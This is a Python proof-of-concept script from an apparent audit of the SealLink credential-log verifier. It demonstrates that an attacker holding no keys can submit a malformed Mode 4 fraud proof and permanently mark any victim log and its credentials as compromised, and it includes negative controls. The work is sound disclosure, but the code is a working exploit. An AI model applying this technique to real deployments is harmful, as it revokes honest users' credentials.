#!/usr/bin/env python3
"""PoC B-01 (BLOCKER): Unauthenticated Zero-Key Global Kill-Switch Against ANY 0x14 Log
via Mode 4 `invalid_checkpoint_chain` + `cp_next_raw_hex` (without `cp_prev`).

Target: SealLink v1.0.0-draft.19 @ fe8cc226fa1f4105bb15206e7299936c70227b0c
Locations:
  - tools/seallink_verifier.py:9366, 9913-9954, 10016-10031 (`verify_log_fraud`)
  - schemas/log.schema.json:510-556 (`LogFraudProof` Mode 4)

Exit 0 iff BOTH the zero-key exploit reproduces AND negative controls hold.
"""

from __future__ import annotations

import copy
import json
import sys
from pathlib import Path

sys.dont_write_bytecode = True
sys.path.insert(0, str(Path(__file__).resolve().parent))

import _audit_helpers as H
import seallink_ref as sl
import seallink_verifier as sv


def build_victim_log_and_cred() -> tuple[dict, dict, str, dict, str, dict]:
    ch = H.make_base_chain(tip_height=200)
    k_vic_o = H.make_kp("victim-owner")
    k_vic_cred = H.make_kp("victim-cred")
    k_vic_seal = H.make_kp("victim-seal")
    k_sub_o = H.make_kp("subject-owner")

    vic_pin = H.register_name(ch, "id/victim-ca", k_vic_o, {"link": {"cred": k_vic_cred["xonly"]}}, height=20)
    sub_pin = H.register_name(ch, "id/holder", k_sub_o, {}, height=25)
    iss_pin = H.make_role_issuer_pin(vic_pin, k_vic_cred)

    # Victim's real genesis seal UTXO and real 0x14 checkpoint at seq=1
    gen_txid = H.h32("victim-gen-tx")
    gen_op = {"txid": gen_txid, "vout": 0}
    H.add_confirmed_tx(
        ch,
        gen_txid,
        height=30,
        inputs=[H.make_p2wpkh_input(H.h32("victim-fund"), 0, k_vic_seal, "vf")],
        outputs={"0": {"script_pubkey_hex": k_vic_seal["spk_hex"], "value_sat": 1000}},
    )

    victim_log_id = sl.compute_log_id(H.NETWORK, H.GENESIS, "cred", vic_pin["name"], vic_pin["registration"], gen_op)

    # Honest credential issued into victim's log at seq=1
    cred_payload = {
        "type": "seallink-credential/1",
        "network": H.NETWORK,
        "genesis": H.GENESIS,
        "issuer": iss_pin,
        "subject": {"mode": "name", "name_pin": sub_pin},
        "credential_kind": "example.org/kyc-v1",
        "claims": {"verified": True},
        "lifecycle": "log_tracked",
        "log_id": victim_log_id,
        "not_before_height": 30,
        "not_after_height": 500,
    }
    cred_env = H.sign_bip340_env(cred_payload, k_vic_cred)
    leaf_d = sl.log_entry_digest(0x01, sl.content_addr(cred_env))
    batch_root, proofs_by_d = sl.build_merkle_tree([leaf_d])
    batch_proof = proofs_by_d[leaf_d]

    cp1_payload = {
        "type": "seallink-log-checkpoint/1",
        "network": H.NETWORK,
        "genesis": H.GENESIS,
        "role": "cred",
        "issuer": iss_pin,
        "log_id": victim_log_id,
        "genesis_seal_outpoint": gen_op,
        "seq": 1,
        "prev_log_outpoint": gen_op,
        "terminal": False,
        "next_log_vout": 1,
        "next_log_policy": k_vic_seal["owner_pol"],
        "batch_count": 1,
        "cumulative_entries_count": 1,
        "batch_root": batch_root,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
    }
    cp1_env = H.sign_bip340_env(cp1_payload, k_vic_cred)
    cp1_txid = H.h32("victim-cp1-tx")
    op14 = sl.encode_opreturn(0x14, sl.content_addr(cp1_env)).hex()
    H.add_confirmed_tx(
        ch,
        cp1_txid,
        height=40,
        inputs=[H.make_p2wpkh_input(gen_txid, 0, k_vic_seal, "vcp1")],
        outputs={
            "0": {"script_pubkey_hex": op14, "value_sat": 0},
            "1": {"script_pubkey_hex": k_vic_seal["spk_hex"], "value_sat": 1000},
        },
        opreturn_hex=op14,
    )
    ch["txs"][gen_txid]["outputs"]["0"]["spent_by_txid"] = cp1_txid

    cred_id = sl.object_id(cred_payload)
    smt_proof = sl.smt_prove({}, f"cred:{cred_id}|*")
    log_ctx = {
        "checkpoint": cp1_env,
        "checkpoint_txid": cp1_txid,
        "batch_proof": batch_proof,
        "smt_proof": smt_proof,
    }
    return ch, cred_env, victim_log_id, cp1_env, cp1_txid, log_ctx


def add_mallory_dummy_0x14(ch: dict, raw_bytes: bytes, label: str) -> tuple[dict, str]:
    """Attacker Mallory holds ZERO victim keys; uses two cheap self-owned dust UTXOs."""
    k_mal = H.make_kp(f"mallory-{label}")
    mal_gen_txid = H.h32(f"mal-gen-{label}")
    mal_gen_op = {"txid": mal_gen_txid, "vout": 0}
    H.add_confirmed_tx(
        ch,
        mal_gen_txid,
        height=50,
        inputs=[H.make_p2wpkh_input(H.h32(f"mal-fund-{label}"), 0, k_mal, f"mf-{label}")],
        outputs={"0": {"script_pubkey_hex": k_mal["spk_hex"], "value_sat": 1000}},
    )
    mal_cp_txid = H.h32(f"mal-cp-{label}")
    mal_op14 = sl.encode_opreturn(0x14, sl.sha256(raw_bytes).hex()).hex()
    H.add_confirmed_tx(
        ch,
        mal_cp_txid,
        height=55,
        inputs=[H.make_p2wpkh_input(mal_gen_txid, 0, k_mal, f"mcp-{label}")],
        outputs={
            "0": {"script_pubkey_hex": mal_op14, "value_sat": 0},
            "1": {"script_pubkey_hex": k_mal["spk_hex"], "value_sat": 1000},
        },
        opreturn_hex=mal_op14,
    )
    ch["txs"][mal_gen_txid]["outputs"]["0"]["spent_by_txid"] = mal_cp_txid
    return mal_gen_op, mal_cp_txid


def main() -> int:
    ch, cred_env, victim_log_id, cp1_env, cp1_txid, log_ctx = build_victim_log_and_cred()
    v = H.new_verifier()
    j = H.new_journal("b01")

    # 1. Baseline: victim's honest log & credential ADMIT cleanly before attack
    r_base_cp = v.verify_log_checkpoint(cp1_env, cp1_txid, sv.ChainView(ch), journal=j)
    assert r_base_cp.verdict == "ADMIT", f"Baseline cp failed: {r_base_cp}"
    r_base_cred = v.verify_credential(cred_env, None, sv.ChainView(ch), journal=j, log_ctx=log_ctx)
    assert r_base_cred.verdict == "ADMIT", f"Baseline cred failed: {r_base_cred}"

    # Verify schema explicitly allows Mode 4 cp_next_raw_hex without cp_prev or issuer
    log_schema = json.loads((H.REPO_ROOT / "schemas" / "log.schema.json").read_text(encoding="utf-8"))
    mode4_branch = log_schema["$defs"]["LogFraudProof"]["oneOf"][2]
    assert "cp_prev" not in mode4_branch["required"] and "issuer" not in mode4_branch["properties"]

    # 2. EXPLOIT: Mallory crafts 2 self-owned dust txs committing malformed bytes "{bad" and targets victim_log_id!
    mal_gen_op, mal_cp_txid = add_mallory_dummy_0x14(ch, b"{not-valid-json", "exploit")
    fraud_kill = {
        "type": "seallink-log-fraud/1",
        "network": H.NETWORK,
        "genesis": H.GENESIS,
        "role": "cred",
        "log_id": victim_log_id,
        "genesis_seal_outpoint": mal_gen_op,
        "fraud_mode": "invalid_checkpoint_chain",
        "cp_next_txid": mal_cp_txid,
        "cp_next_raw_hex": b"{not-valid-json".hex(),
    }

    r_fraud = v.verify_log_fraud(fraud_kill, sv.ChainView(ch), journal=j)
    print(f"[EXPLOIT] verify_log_fraud(zero-key Mode 4) -> verdict={r_fraud.verdict}, code={r_fraud.refusal_code}, details={r_fraud.details}")
    assert r_fraud.verdict == "ADMIT", f"Expected exploit ADMIT, got {r_fraud}"
    assert r_fraud.details.get("fraud_proven") is True
    assert r_fraud.details.get("closure_cause") == "LOG_COMPROMISED"
    assert r_fraud.details.get("log_id") == victim_log_id

    # 3. Impact: Victim's honest log & credential are now PERMANENTLY BRICKED (LOG_COMPROMISED) in journal!
    r_after_cp = v.verify_log_checkpoint(cp1_env, cp1_txid, sv.ChainView(ch), journal=j)
    r_after_cred = v.verify_credential(cred_env, None, sv.ChainView(ch), journal=j, log_ctx=log_ctx)
    print(f"[IMPACT]  post-attack verify_log_checkpoint -> verdict={r_after_cp.verdict}, code={r_after_cp.refusal_code}")
    print(f"[IMPACT]  post-attack verify_credential     -> verdict={r_after_cred.verdict}, code={r_after_cred.refusal_code}")
    assert r_after_cp.verdict == "REFUSE" and r_after_cp.refusal_code == "LOG_COMPROMISED"
    assert r_after_cred.verdict == "REFUSE" and r_after_cred.refusal_code == "LOG_COMPROMISED"

    # 4. Also prove attack kills ANY arbitrary target log_id & role (e.g., notary / release / handed-over log!)
    arbitrary_notary_lid = H.h32("some-handed-over-notary-log-L42")
    fraud_any = {**fraud_kill, "role": "notary", "log_id": arbitrary_notary_lid}
    j2 = H.new_journal("b01-any")
    r_any = v.verify_log_fraud(fraud_any, sv.ChainView(ch), journal=j2)
    print(f"[EXPLOIT] arbitrary notary log_id kill      -> verdict={r_any.verdict}, details={r_any.details}")
    assert r_any.verdict == "ADMIT" and j2.lookup_closure({"log_id": arbitrary_notary_lid, "role": "notary", "subject_kind": "log"}) is not None

    # 5. NEGATIVE CONTROL 1: If cp_next_raw_hex parses as a valid seallink-log-checkpoint/1, verify_log_fraud refuses CHAIN_FRAME_INVALID
    j_neg = H.new_journal("b01-neg")
    valid_raw = sl.jcs_encode(cp1_env)
    mal_gen_op2, mal_cp_txid2 = add_mallory_dummy_0x14(ch, valid_raw, "neg-valid")
    fraud_neg_valid = {
        **fraud_kill,
        "genesis_seal_outpoint": mal_gen_op2,
        "cp_next_txid": mal_cp_txid2,
        "cp_next_raw_hex": valid_raw.hex(),
    }
    r_neg1 = v.verify_log_fraud(fraud_neg_valid, sv.ChainView(ch), journal=j_neg)
    print(f"[CONTROL] valid checkpoint bytes in raw_hex -> verdict={r_neg1.verdict}, code={r_neg1.refusal_code}")
    assert r_neg1.verdict == "REFUSE" and r_neg1.refusal_code == "CHAIN_FRAME_INVALID"
    assert not j_neg.closures

    # 6. NEGATIVE CONTROL 2: Using parsed `cp_next` instead of `cp_next_raw_hex` runs _auth_cp -> compute_log_id mismatch -> REFUSE
    cp_forged = copy.deepcopy(cp1_env)
    cp_forged["payload"]["genesis_seal_outpoint"] = mal_gen_op2
    cp_forged["payload"]["prev_log_outpoint"] = mal_gen_op2
    cp_forged["payload"]["checkpoints_root"] = "11" * 32  # intentionally bad seq=1 root
    mal_gen_op3, mal_cp_txid3 = add_mallory_dummy_0x14(ch, sl.jcs_encode(cp_forged), "neg-parsed")
    fraud_neg_parsed = {
        "type": "seallink-log-fraud/1",
        "network": H.NETWORK,
        "genesis": H.GENESIS,
        "role": "cred",
        "log_id": victim_log_id,
        "genesis_seal_outpoint": mal_gen_op3,
        "fraud_mode": "invalid_checkpoint_chain",
        "cp_next": cp_forged,
        "cp_next_txid": mal_cp_txid3,
    }
    r_neg2 = v.verify_log_fraud(fraud_neg_parsed, sv.ChainView(ch), journal=j_neg)
    print(f"[CONTROL] parsed cp_next with spoofed gen   -> verdict={r_neg2.verdict}, code={r_neg2.refusal_code}")
    assert r_neg2.verdict == "REFUSE" and r_neg2.refusal_code == "CHAIN_FRAME_INVALID"
    assert not j_neg.closures

    print("PASS: PoC B-01 reproduced zero-key global 0x14 log kill-switch + negative controls verified.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
